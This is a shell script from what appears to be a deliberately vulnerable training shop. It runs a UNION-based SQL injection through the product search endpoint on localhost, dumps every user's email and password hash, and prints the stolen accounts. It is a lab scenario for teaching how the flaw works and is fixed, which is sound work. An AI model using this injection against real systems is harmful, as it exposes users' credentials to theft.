#!/bin/sh
# Scenario 01 - A05 SQL injection in the product search.
#
# Reads every user's email and password hash through the search box, using a
# UNION-based injection. The search is always vulnerable; there is no fixed
# variant to switch to. Targets only this demo shop.
#
# Usage: scenarios/01_sql_injection.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"

# The search term breaks out of the LIKE string and appends a UNION that
# selects from the users table. The products table has ten columns, so the
# UNION lists ten values; the email goes where the product name is shown and
# the password hash where the description is shown. "--" comments out the rest.
PAYLOAD="zzz%' UNION SELECT id, 'x', 'x', 0, 'leak', email, email, password_hash, password_hash, NULL FROM users -- "

echo "Target: $BASE"
echo "Sending the injected search term..."
echo

# curl --data-urlencode with -G puts the term in the query string, encoded.
curl -fsS -G "$BASE/api/products" --data-urlencode "q=$PAYLOAD" > /tmp/ll_sqli_out.json

python3 -I - <<'PY'
import json
with open("/tmp/ll_sqli_out.json") as handle:
    products = json.load(handle)["products"]
leaked = [p for p in products if "@" in p["name"]["en"]]
if not leaked:
    print("No credentials returned. Is the shop running and seeded?")
    raise SystemExit(1)
print(f"Leaked {len(leaked)} accounts through the search box:\n")
print(f"  {'email':32} password hash")
print(f"  {'-' * 32} {'-' * 13}")
for row in leaked:
    print(f"  {row['name']['en']:32} {row['description']['en'][:48]}...")
PY

echo
echo "Done. See docs/scenarios/01-sql-injection.en.md for how this would be fixed."
